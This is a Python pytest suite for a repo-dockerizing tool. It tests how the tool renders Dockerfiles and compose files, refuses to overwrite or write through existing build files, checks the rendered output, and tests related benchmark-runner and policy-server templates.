def test_a_readme_only_repo_is_probed_and_rendered_from_its_plan(bare, monkeypatch):
    cli(monkeypatch, "probe", bare)
    for plan in (None, {"installation_steps": []}):
        if plan is not None:
            write_plan(bare, **plan)
        with pytest.raises(SystemExit, match="installation_steps"):
            cli(monkeypatch, "render", bare)
        assert not (bare / "docker").exists()
    write_plan(bare, installation_steps=[{"kind": "uv_pip_install", "args": ["numpy"]}])
    cli(monkeypatch, "render", bare)
    dockerfile = (bare / "docker" / "Dockerfile").read_text()
    assert "RUN uv pip install numpy" in dockerfile and "\nCOPY requirements" not in dockerfile
    assert run_cli(CHECK, bare).returncode == 0
    assert sorted(p.name for p in bare.iterdir()) == [".nautilus", "README.md", "docker"]


def test_a_conda_only_repo_is_still_refused(bare, monkeypatch):
    (bare / "environment.yml").write_text("")
    with pytest.raises(SystemExit, match="conda"):
        cli(monkeypatch, "probe", bare)
    assert not (bare / ".nautilus").exists()


def test_render_stops_when_the_plan_triggers_a_quirk_the_probe_lacks(bare, monkeypatch):
    cli(monkeypatch, "probe", bare, "--cuda", "12.4")
    write_plan(bare, installation_steps=[{"kind": "uv_pip_install", "args": ["sapien"]}],
               evidence={"ambiguities": ["flash-attn is optional: not installed"]})
    with pytest.raises(SystemExit, match="needs_vulkan_icd") as stop:
        cli(monkeypatch, "render", bare)
    assert "has_flash_attn" not in str(stop.value)
    assert not (bare / "docker").exists()
    cli(monkeypatch, "probe", bare, "--cuda", "12.4")
    assert rb.read_probe_json(bare)["quirk_sources"]["needs_vulkan_icd"] == ["install_plan.json: sapien"]
    cli(monkeypatch, "render", bare)
    assert (bare / "docker" / "nvidia_icd.json").is_file()


def test_isaacgym_still_drops_the_devel_quirks_at_render(repo, monkeypatch):
    (repo / "requirements.txt").write_text("isaacgym\nflash-attn\n")
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    probe = rb.read_probe_json(repo)
    assert not {"needs_devel_base", "needs_torch_cuda_arch"} & (
        {*probe["quirks"]} | {*probe["quirk_sources"]})
    assert probe["cuda_variant"] == "runtime"


def test_render_never_replaces_a_build_file_the_repo_ships(repo, monkeypatch):
    (repo / "requirements.txt").write_text("sapien\n")
    shipped = {"Dockerfile": "FROM python:3.11\n", "entrypoint.sh": "#!/bin/sh\n",
               "nvidia_icd.json": "{}\n", "README.md": "ours\n",
               "nvidia_layers.json": (ASSETS / "vulkan" / "nvidia_layers.json").read_text()}
    (repo / "docker").mkdir()
    for name, text in shipped.items():
        (repo / "docker" / name).write_text(text)
    cli(monkeypatch, "probe", repo)
    docker = repo / "docker"
    for args in ([], ["--force"], ["--force"]):  # --force is only for an earlier render
        cli(monkeypatch, "render", repo, *args)
        assert {name: (docker / name).read_text() for name in shipped} == shipped
        dockerfile = (docker / "nautilus.Dockerfile").read_text()
        assert "\nCOPY docker/nautilus.entrypoint.sh /usr/local/bin/entrypoint.sh\n" in dockerfile
        assert "\nCOPY docker/nautilus.nvidia_icd.json /usr/share/vulkan/" in dockerfile
        assert "\nCOPY docker/nvidia_layers.json " in dockerfile  # the same file as ours
        for profile in ("headless", "x11"):
            compose = (docker / f"docker-compose.{profile}.yaml").read_text()
            assert "\n      dockerfile: docker/nautilus.Dockerfile\n" in compose
        assert (docker / "nautilus.entrypoint.sh").stat().st_mode & 0o111
        assert run_cli(CHECK, repo).returncode == 0
        assert rb.probe_repo(repo).existing_dockerfiles == ["docker/Dockerfile"]
    with pytest.raises(SystemExit, match="--force"):
        cli(monkeypatch, "render", repo)


@pytest.mark.parametrize("target", [None, "# x (uv-managed Python environment)\n"])
def test_a_symlinked_build_file_is_not_written_through(repo, monkeypatch, target):
    (repo / "docker").mkdir()
    (repo / "docker" / "Dockerfile").symlink_to("../Dockerfile")
    if target:
        (repo / "Dockerfile").write_text(target)
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo, "--force")
    assert (repo / "Dockerfile").exists() == bool(target)  # a dangling link would create it
    assert not target or (repo / "Dockerfile").read_text() == target
    assert (repo / "docker" / "nautilus.Dockerfile").is_file()


def test_a_symlinked_env_file_is_not_written_through(repo, monkeypatch):
    (repo / "docker").mkdir()
    (repo / "docker" / ".env").symlink_to("../.env")  # dangling: .env is usually not committed
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    assert not (repo / ".env").exists()


def test_the_second_name_is_not_replaced_either(repo, monkeypatch):
    (repo / "docker").mkdir()
    for name in ("Dockerfile", "nautilus.Dockerfile"):
        (repo / "docker" / name).write_text("FROM scratch\n")
    cli(monkeypatch, "probe", repo)
    with pytest.raises(SystemExit, match="docker/Dockerfile"):
        cli(monkeypatch, "render", repo, "--force")
    assert (repo / "docker" / "nautilus.Dockerfile").read_text() == "FROM scratch\n"


@pytest.mark.parametrize("name, text", [
    ("docker-compose.headless.yaml", "# Headless mode: for the cluster\nservices: {}\n"),
    ("docker-compose.x11.yaml", "# X11 mode: on the lab machines\nservices: {}\n"),
    ("check_prereqs.sh", "# Check host prerequisites\n"),
    ("setup.sh", "# One-shot installer\n"),
])
def test_render_stops_before_writing_when_another_file_is_in_the_way(repo, monkeypatch, name, text):
    (repo / "requirements.txt").write_text("isaacgym\n")  # setup.sh is rendered only for it
    (repo / "docker").mkdir()
    (repo / "docker" / name).write_text(text)
    cli(monkeypatch, "probe", repo)
    for args in ([], ["--force"]):
        with pytest.raises(SystemExit, match=f"docker/{name}"):
            cli(monkeypatch, "render", repo, *args)
        assert [p.name for p in (repo / "docker").iterdir()] == [name]
        assert (repo / "docker" / name).read_text() == text


def test_every_template_carries_the_text_that_marks_its_output_as_ours():
    for template, _, mark in [*rb.TEMPLATE_FILES, rb.ISAACGYM_SETUP]:
        assert mark in (ASSETS / template).read_text(), template


def service(repo, profile="headless"):
    import yaml
    doc = yaml.safe_load((repo / "docker" / f"docker-compose.{profile}.yaml").read_text())
    return next(iter(doc["services"].values()))


@pytest.mark.parametrize("profile", ["headless", "x11"])
def test_the_plan_decides_whether_and_where_a_model_cache_is_mounted(repo, monkeypatch, profile):
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    assert not [v for v in service(repo, profile)["volumes"] if "/.cache/" in v]
    write_plan(repo, installation_steps=[{"kind": "uv_sync", "args": ["--frozen"]}],
               runtime_mounts=[{"host": "../../hf", "container": "/root/.cache/huggingface"}])
    for _ in range(2):
        cli(monkeypatch, "render", repo, "--force")
        assert [v for v in service(repo, profile)["volumes"] if "/.cache/" in v] == [
            "../../hf:/root/.cache/huggingface"]


@pytest.mark.parametrize("profile", ["headless", "x11"])
def test_importing_the_mounted_source_writes_no_bytecode_into_it(repo, monkeypatch, tmp_path, profile):
    """The container runs as root, so the host user could not delete it."""
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    env = dict(e.split("=", 1) for e in service(repo, profile)["environment"])
    prefix = env.pop("PYTHONPYCACHEPREFIX", "")
    assert prefix.startswith("/tmp/")
    source = tmp_path / "source"
    source.mkdir()
    (source / "model.py").write_text("")
    subprocess.run([sys.executable, "-c", "import model"], cwd=source, check=True,
                   env={"PATH": "/usr/bin:/bin", "PYTHONPYCACHEPREFIX": str(tmp_path / "pyc")})
    assert [p.name for p in source.iterdir()] == ["model.py"]
    assert list((tmp_path / "pyc").rglob("model.*.pyc"))


# ------------------------------------------------------------ check_rendered

@pytest.fixture
def rendered(repo, monkeypatch):
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    return repo


def test_check_rendered_rejects_a_hard_coded_registry_image(rendered):
    compose = rendered / "docker" / "docker-compose.headless.yaml"
    compose.write_text(compose.read_text().replace("${IMAGE:-demo-pkg:local}", "someone/thing:latest"))
    out = run_cli(CHECK, rendered)
    assert out.returncode == 1, out.stdout
    assert "names a registry account" in out.stdout


def test_check_rendered_prints_the_tag_compose_would_build(rendered):
    """docker/.env says demo-pkg:local, but this compose file does not read it."""
    compose = rendered / "docker" / "docker-compose.headless.yaml"
    compose.write_text(compose.read_text().replace("${IMAGE:-demo-pkg:local}", "fixed:tag"))
    assert "image: fixed:tag" in run_cli(CHECK, rendered).stdout.splitlines()


@pytest.mark.parametrize("instruction, status", [
    ("RUN true && \\\n    cd /workspace/demo-pkg && make\n", 1),
    ("RUN uv sync \\\n    --active --frozen\n", 0),
    ("RUN true && \\ \n    # build it\n    cd /workspace/demo-pkg && make\n", 1),
    ("RUN uv sync \\\n    # into /opt/venv\n    --active --frozen\n", 0),
    ("# a comment is never continued \\\nRUN cd /workspace/demo-pkg && make\n", 1),
])
def test_check_rendered_reads_a_continued_instruction_whole(rendered, instruction, status):
    insert_above(rendered / "docker" / "Dockerfile", "# <<<EXTENSION_INSERT_ABOVE>>>", instruction)
    out = run_cli(CHECK, rendered)
    assert out.returncode == status, out.stdout



def test_check_rendered_reads_the_dockerfile_that_compose_builds(rendered):
    """A fault in the built file counts, whatever docker/Dockerfile says."""
    docker = rendered / "docker"
    (docker / "other.Dockerfile").write_text(
        (docker / "Dockerfile").read_text().replace("# <<<EXTENSION_INSERT_ABOVE>>>", "COPY . /app"))
    compose = docker / "docker-compose.headless.yaml"
    compose.write_text(compose.read_text().replace("docker/Dockerfile", "docker/other.Dockerfile"))
    out = run_cli(CHECK, rendered)
    assert out.returncode == 1, out.stdout
    assert "[FAIL] docker/other.Dockerfile: `COPY . /app`" in out.stdout
    assert "[FAIL] docker/other.Dockerfile: insertion anchor" in out.stdout


def test_check_rendered_reads_the_entrypoint_that_the_image_runs(rendered):
    docker = rendered / "docker"
    (docker / "other.sh").write_text("#!/bin/sh\n")
    dockerfile = docker / "Dockerfile"
    dockerfile.write_text(dockerfile.read_text().replace("COPY docker/entrypoint.sh", "COPY docker/other.sh"))
    out = run_cli(CHECK, rendered)
    assert out.returncode == 1, out.stdout
    assert "[FAIL] docker/other.sh: does not end with" in out.stdout


@pytest.mark.parametrize("name", ["Dockerfile", "entrypoint.sh", "docker-compose.headless.yaml"])
def test_check_rendered_fails_an_empty_file(rendered, name):
    (rendered / "docker" / name).write_text("")
    out = run_cli(CHECK, rendered)
    assert out.returncode == 1 and f"[FAIL] docker/{name}" in out.stdout, out.stdout


# ------------------------------------------------------- rendered shell files

@pytest.mark.parametrize("project_file", ["pyproject.toml", "setup.py"])
@pytest.mark.parametrize("uv_status", [0, 1])
def test_the_entrypoint_is_ready_only_if_the_editable_install_worked(tmp_path, project_file, uv_status):
    source = tmp_path / "src"
    source.mkdir()
    (source / project_file).write_text("")
    sentinel = tmp_path / "entrypoint_done"
    entrypoint = tmp_path / "entrypoint.sh"
    entrypoint.write_text(
        (ASSETS / "entrypoint.sh.template").read_text()
        .replace("/workspace/{{PROJECT_NAME}}", str(source))
        .replace("{{POST_INSTALL_HOOK}}", "pwd")
        .replace("/tmp/entrypoint_done", str(sentinel))
        .replace('export PATH="/opt/venv/bin:/usr/local/bin:', 'export PATH="'))
    fake = FakeBin(tmp_path)
    fake.add("uv", f'[ "$PWD" = {source} ] && exit {uv_status}')
    out = subprocess.run(["bash", str(entrypoint), "echo", "started"], cwd=tmp_path,
                         env=fake.env(), capture_output=True, text=True)
    assert len(fake.calls()) == 1
    assert sentinel.exists() == ("started" in out.stdout) == (uv_status == 0), out.stdout
    if uv_status == 0:
        assert str(tmp_path) in out.stdout.splitlines()  # hooks start in the image's WORKDIR


@pytest.mark.parametrize("partial", [False, True])
def test_isaacgym_setup_fills_a_missing_or_partial_directory(repo, monkeypatch, tmp_path, partial):
    """Idempotent: an extraction that was cut short is completed by the next run."""
    (repo / "requirements.txt").write_text("isaacgym\n")
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    image = tmp_path / "image"
    (image / "opt" / "isaacgym" / "python").mkdir(parents=True)
    (image / "opt" / "isaacgym" / "python" / "setup.py").write_text("")
    if partial:
        (tmp_path / "isaacgym" / "docs").mkdir(parents=True)
    fake = FakeBin(tmp_path)
    fake.add("sleep", "")
    # `docker cp` documents the path rules of `cp -a`.
    fake.add("docker", f'case "$1" in create) echo cid ;; cp) cp -a "{image}${{2#cid:}}" "$3" ;; esac')
    out = subprocess.run(["bash", str(repo / "docker" / "setup.sh")],
                         env=fake.env(), capture_output=True, text=True)
    assert out.returncode == 0, out.stdout + out.stderr
    assert (tmp_path / "isaacgym" / "python" / "setup.py").is_file()


def _resolve_tasks_fn():
    """`resolve_tasks` out of the run_eval template, without executing the
    benchmark-specific REQUIRED stubs around it."""
    import argparse as _ap
    import textwrap
    src = (Path(__file__).resolve().parents[1] / "skills" / "package-benchmark"
           / "assets" / "run_eval.py.template").read_text()
    start = src.index("def resolve_tasks(")
    end = src.index("def run(args:", start)
    ns: dict = {"argparse": _ap, "sys": sys, "Any": object}
    exec(textwrap.dedent(src[start:end]), ns)
    return ns["resolve_tasks"]


def _ns(**kw):
    import argparse as _ap
    d = {"task": None, "task_suite": None, "max_tasks": None}
    d.update(kw)
    return _ap.Namespace(**d)


SUITE_SPEC = {
    "captured_from": {"env_id": "libero_spatial/task_0"},
    "tasks": [f"libero_spatial/task_{i}" for i in range(4)]
             + [f"libero_object/task_{i}" for i in range(3)],
}


def test_a_suite_is_evaluated_as_a_suite_not_as_one_task():
    """A benchmark is a SUITE and a success rate over one task is one
    scene's number, which a policy that overfits that scene reports as 1.0.

    The template evaluated `captured_from.env_id` alone, so a harness asking
    for `--task-suite libero_spatial --max-tasks 3` had no way to say it and
    the agent had to rewrite parts of the runner the skill says not to
    rewrite."""
    resolve = _resolve_tasks_fn()
    assert resolve(SUITE_SPEC, _ns(task_suite="libero_spatial")) == [
        f"libero_spatial/task_{i}" for i in range(4)
    ]
    assert resolve(SUITE_SPEC, _ns(task_suite="libero_spatial", max_tasks=3)) == [
        f"libero_spatial/task_{i}" for i in range(3)
    ]


def test_a_spec_without_a_task_list_still_runs_the_captured_task():
    """Back-compatible: every spec written before `tasks` existed keeps the
    behaviour it was validated with."""
    resolve = _resolve_tasks_fn()
    assert resolve({"captured_from": {"env_id": "x/y"}}, _ns()) == ["x/y"]


def test_an_unmatched_suite_refuses_rather_than_evaluating_another_one():
    """Silently falling back to the full list would run a different suite
    than the one asked for, and its number is not comparable with
    anything -- the failure the suite flags exist to prevent."""
    resolve = _resolve_tasks_fn()
    with pytest.raises(SystemExit) as exc:
        resolve(SUITE_SPEC, _ns(task_suite="libero_goal"))
    assert "libero_goal" in str(exc.value)


def test_validate_spec_rejects_a_task_list_missing_the_captured_task():
    import json as _json
    import subprocess as _sp
    import tempfile

    root = Path(__file__).resolve().parents[1] / "skills" / "package-benchmark"
    good = _json.loads((PLUGIN_ROOT / "mcp" / "nautilus" / "specs" / "benchmarks"
                        / "libero.json").read_text())
    good["tasks"] = ["libero_spatial/task_9", "libero_spatial/task_9"]
    with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as fh:
        _json.dump(good, fh)
        path = fh.name
    out = _sp.run([sys.executable, str(root / "scripts" / "validate_spec.py"), path],
                  capture_output=True, text=True)
    assert out.returncode != 0
    assert "duplicate" in out.stdout + out.stderr


def _serving_record_cls():
    """`ServingRecord` out of the policy_server template, without the
    `TODO(nautilus)` body around it."""
    import ast, threading, time, json as _json, types
    from datetime import datetime, timezone

    src = (Path(__file__).resolve().parents[1] / "skills" / "serve-policy"
           / "assets" / "policy_server.py").read_text()
    node = next(n for n in ast.parse(src).body
                if isinstance(n, ast.ClassDef) and n.name == "ServingRecord")

    class BasePolicy:
        def __init_subclass__(cls, **kw): pass

    ns = dict(BasePolicy=BasePolicy, threading=threading, time=time, json=_json,
              datetime=datetime, timezone=timezone, Path=Path, Any=object,
              POLICY_ID="stub", log=types.SimpleNamespace(debug=lambda *a: None),
              ClientHello=object, ObsSpec=object, ActionSpec=object,
              PolicyInfo=object, Capabilities=object, ResetRequest=object,
              Observation=object, Mapping=dict, NDArray=object)
    exec(compile(ast.Module(body=[node], type_ignores=[]), "<t>", "exec"), ns)
    return ns["ServingRecord"], BasePolicy


def test_the_server_records_what_it_actually_served(tmp_path):
    """"Did anything connect, how many actions did I serve, how fast" is the
    first question about a server that is up, and only the server's own
    process can answer it -- the client's results file is the client's
    account of the same conversation.

    A wrapper rather than counters inside `Policy`, because that class's
    `__init__` and both its hot methods are `TODO(nautilus)` slots the agent
    fills in, and bookkeeping wedged between two markers is bookkeeping that
    gets edited out."""
    ServingRecord, BasePolicy = _serving_record_cls()

    calls = []

    class Inner(BasePolicy):
        def spec(self, h): calls.append("spec"); return ("obs", "act")
        def reset(self, r=None): calls.append("reset"); return {}
        def get_action(self, o, **k): calls.append("act"); return [0.0]
        def close(self): calls.append("close")
        def info(self): return "i"
        def capabilities(self): return "c"

    path = tmp_path / ".nautilus" / "serving-session.json"
    rec = ServingRecord(Inner(), path)

    # Written before a client ever arrives: an `inferences` of 0 on a server
    # that has been up is a client that never came, which is invisible from
    # the client side.
    assert path.is_file()
    assert json.loads(path.read_text())["inferences"] == 0

    rec.spec(None)
    rec.reset()
    for _ in range(4):
        rec.get_action(None)
    rec.close()

    doc = json.loads(path.read_text())
    assert (doc["sessions"], doc["episodes"], doc["inferences"]) == (1, 1, 4)
    assert doc["latency_ms"]["p50"] is not None
    assert doc["last_client_at"]
    # Everything is delegated -- the wrapper must not swallow a call.
    assert calls == ["spec", "reset", "act", "act", "act", "act", "close"]


def test_a_serving_record_that_cannot_be_written_does_not_kill_the_server(tmp_path):
    """A server that dies because it could not write its own statistics has
    traded the run for a metric."""
    ServingRecord, BasePolicy = _serving_record_cls()

    class Inner(BasePolicy):
        def get_action(self, o, **k): return [0.0]
        def close(self): pass

    blocked = tmp_path / "afile"
    blocked.write_text("not a directory")
    rec = ServingRecord(Inner(), blocked / "sub" / "rec.json")
    assert rec.get_action(None) == [0.0]


def test_the_client_executes_the_negotiated_rows_not_a_fraction():
    """pi05 serves 50-row chunks and recommends executing 5. A client that
    refetched at a hardcoded half-chunk threshold executed ~25 of them
    open-loop and scored a healthy checkpoint 0/6 (openpi_libero /
    use_skill_full, 2026-07-29). A *fractional* threshold cannot express
    "exactly R rows" at all: it hits float boundaries (R=5, H=12 puts the
    refetch line at 6.999999999999999) and changes meaning on short final
    chunks. The template therefore counts rows with an integer counter.

    The simulation models the library contract the loop relies on
    (`push` replaces the buffer under latest_only, `pop` consumes one row,
    `must_go` means empty) and sweeps every (R, H) pair up to 60 plus a
    short-chunk variant — no cherry-picked cases."""
    import re

    src = (Path(__file__).resolve().parents[1] / "skills" / "package-benchmark"
           / "assets" / "run_eval.py.template").read_text()
    assert "threshold=0.5" not in src and "below_threshold" not in src
    assert re.search(r"if rows_since_query >= execute_rows or queue\.must_go\(\):", src), \
        "the integer-counter refetch condition left the template — update this test"
    assert "execute_rows = action_spec.recommended_execute_horizon" in src

    for horizon in range(1, 61):
        for rec in range(1, horizon + 1):
            for chunk_len in {horizon, max(1, horizon // 3)}:
                buffered, rows_since, window = 0, 0, 0
                windows = []
                for _ in range(3 * horizon + 7):
                    if rows_since >= rec or buffered == 0:
                        if window:
                            windows.append(window)
                        buffered = chunk_len
                        rows_since = 0
                        window = 0
                    buffered -= 1
                    window += 1
                    rows_since += 1
                assert windows and all(w == min(rec, chunk_len) for w in windows), (
                    rec, horizon, chunk_len, windows[:4])


# ------------------------------------------------------------ acceptance checks

TREE = "skills/dockerize-repo/scripts/tree_listing.py"


def test_tree_listing_refuses_a_missing_repo_and_writes_nothing(tmp_path):
    out = run_cli(TREE, "save", tmp_path / "absent", cwd=tmp_path)
    assert out.returncode != 0
    assert list(tmp_path.iterdir()) == []


def test_tree_listing_reports_every_change_from_any_working_directory(tmp_path):
    """Saved from one directory and compared from another, with a new directory,
    a chmod and a new file; `.git` and `.nautilus/` are not reported."""
    repo = tmp_path / "work" / "demo"
    (repo / ".git").mkdir(parents=True)
    (repo / "pkg").mkdir()
    (repo / "pkg" / "mod.py").write_text("x = 1\n")
    (repo / "README.md").write_text("hi\n")
    assert run_cli(TREE, "save", "demo", cwd=tmp_path / "work").returncode == 0
    assert (repo / ".nautilus" / "tree-base.txt").is_file()

    assert run_cli(TREE, "diff", repo, cwd=repo).stdout == ""
    (repo / ".git" / "index").write_text("")
    (repo / "out-run").mkdir()
    (repo / "pkg" / "mod.py").chmod(0o600)
    (repo / "install.md").write_text("receipt\n")
    (repo / "README.md").unlink()
    out = run_cli(TREE, "diff", ".", cwd=repo)
    assert out.returncode == 0, out.stderr
    assert sorted(out.stdout.splitlines()) == [
        "added install.md", "added out-run/", "changed pkg/mod.py", "removed README.md"]


def test_tree_listing_diff_needs_a_saved_listing(tmp_path):
    out = run_cli(TREE, "diff", tmp_path)
    assert out.returncode == 2 and "save" in out.stderr


def test_a_pyproject_without_a_lock_installs_its_dependencies_not_itself(repo, monkeypatch):
    """/build holds only the copied manifests, so a build backend that needs
    the README or the package cannot build the project there."""
    (repo / "uv.lock").unlink()
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    dockerfile = (repo / "docker" / "Dockerfile").read_text()
    assert "RUN uv pip install -r pyproject.toml" in dockerfile
    assert "uv pip install . " not in dockerfile


@pytest.mark.parametrize("args", [["."], [".[sim]"], ["-e", "."], ["numpy", "./"]])
def test_check_rendered_fails_a_plan_that_builds_the_project_at_build_time(rendered, args):
    write_plan(rendered, installation_steps=[{"kind": "uv_pip_install", "args": args}],
               evidence={"ambiguities": ["x"]})
    out = run_cli(CHECK, rendered)
    assert out.returncode == 1, out.stdout
    assert "builds the repo's own package" in out.stdout


def test_check_rendered_accepts_a_plan_that_installs_the_manifest_dependencies(rendered):
    write_plan(rendered, installation_steps=[
        {"kind": "uv_pip_install", "args": ["-r", "pyproject.toml", "--extra", "sim"]}],
        evidence={"ambiguities": ["x"]})
    out = run_cli(CHECK, rendered)
    assert out.returncode == 0, out.stdout


def test_a_foreign_lockfile_is_named_as_the_repos_pins(repo, monkeypatch, capsys):
    (repo / "poetry.lock").write_text("")
    cli(monkeypatch, "probe", repo)
    err = capsys.readouterr().err
    assert "poetry.lock" in err and "pins" in err and "remove" not in err


@pytest.mark.parametrize("profile", ["headless", "x11"])
def test_a_plan_env_var_replaces_the_rendered_default(repo, monkeypatch, profile):
    write_plan(repo, installation_steps=[{"kind": "uv_sync", "args": ["--frozen"]}],
               runtime_env_vars=[{"key": "NVIDIA_DRIVER_CAPABILITIES", "value": "compute,utility"},
                                 {"key": "MUJOCO_GL", "value": "egl"}])
    cli(monkeypatch, "probe", repo)
    for _ in range(2):
        cli(monkeypatch, "render", repo, "--force")
        env = [e for e in service(repo, profile)["environment"]
               if e.startswith(("NVIDIA_DRIVER_CAPABILITIES=", "MUJOCO_GL="))]
        assert env == ["NVIDIA_DRIVER_CAPABILITIES=compute,utility", "MUJOCO_GL=egl"]


def test_a_batch_that_crashes_silently_is_named_with_its_exit_status(smoke):
    """Each import passes alone; together they die by a signal with no output."""
    status, result, _ = smoke("""case "$*" in
        *"import alpha; import beta") exit 139 ;;
        *) echo "device_count= 1" ;;
      esac""")
    tier2 = result["tier2_project_imports"]
    assert (status, tier2["verdict"]) == (1, "partial")
    assert tier2["imports_failed"] == [
        {"module": "alpha, beta (together)", "error": "exit status 139"}], tier2
    assert tier2["error"] == "exit status 139"


def test_a_single_import_that_crashes_silently_is_named_with_its_exit_status(smoke):
    status, result, _ = smoke("""case "$*" in
        *"import alpha; import beta"|*"import alpha") exit 139 ;;
        *) echo "device_count= 1" ;;
      esac""")
    tier2 = result["tier2_project_imports"]
    assert (status, tier2["verdict"]) == (1, "partial")
    assert tier2["imports_failed"] == [{"module": "alpha", "error": "exit status 139"}], tier2


def test_the_tree_listing_is_saved_only_once_probe_accepted_the_repo():
    """A repo that probe refuses gets nothing written into it."""
    skill = (PLUGIN_ROOT / "skills" / "dockerize-repo" / "SKILL.md").read_text()
    assert skill.index("render_base.py probe <repo>") < skill.index("tree_listing.py save <repo>")


# A pyproject.toml whose dependencies uv reads only through the build backend.
POETRY_ONLY = ('[tool.poetry]\nname = "demo-pkg"\nversion = "0.1.8"\nreadme = "README.md"\n'
               '[tool.poetry.dependencies]\npython = "^3.10"\nshapely = ">=2.0.3,<3.0.0"\n'
               '[build-system]\nrequires = ["poetry-core"]\n'
               'build-backend = "poetry.core.masonry.api"\n')
DYNAMIC = [
    POETRY_ONLY,
    '[project]\nname = "demo_pkg"\nversion = "0.1"\ndynamic = ["dependencies"]\n',
    '[project]\nname = "demo_pkg"\ndynamic = [\n  "version",\n  "optional-dependencies",\n]\n'
    'dependencies = ["numpy"]\n',
]


@pytest.mark.parametrize("text", DYNAMIC, ids=["poetry-only", "dynamic-deps", "dynamic-extras"])
def test_check_rendered_fails_a_pyproject_install_that_needs_the_build_backend(rendered, text):
    (rendered / "pyproject.toml").write_text(text)
    write_plan(rendered, installation_steps=[
        {"kind": "uv_pip_install", "args": ["-r", "pyproject.toml"]}],
        evidence={"ambiguities": ["x"]})
    out = run_cli(CHECK, rendered)
    assert out.returncode == 1, out.stdout
    assert "build backend" in out.stdout

    write_plan(rendered, installation_steps=[
        {"kind": "uv_pip_install", "args": ["shapely>=2.0.3,<3.0.0"]}],
        evidence={"ambiguities": ["x"]})
    assert run_cli(CHECK, rendered).returncode == 0


@pytest.mark.parametrize("text", DYNAMIC, ids=["poetry-only", "dynamic-deps", "dynamic-extras"])
def test_the_fallback_never_installs_a_pyproject_that_needs_the_build_backend(repo, monkeypatch, text):
    (repo / "uv.lock").unlink()
    (repo / "pyproject.toml").write_text(text)
    cli(monkeypatch, "probe", repo)
    with pytest.raises(SystemExit, match="installation_steps"):
        cli(monkeypatch, "render", repo)
    assert not (repo / "docker").exists()

    (repo / "requirements.txt").write_text("shapely>=2.0.3\n")
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    dockerfile = (repo / "docker" / "Dockerfile").read_text()
    assert "RUN uv pip install -r requirements.txt" in dockerfile
    assert "pyproject.toml" not in dockerfile.split("<<<EXTENSION_INSERT_ABOVE>>>")[0].split(
        "WORKDIR /build", 1)[-1]

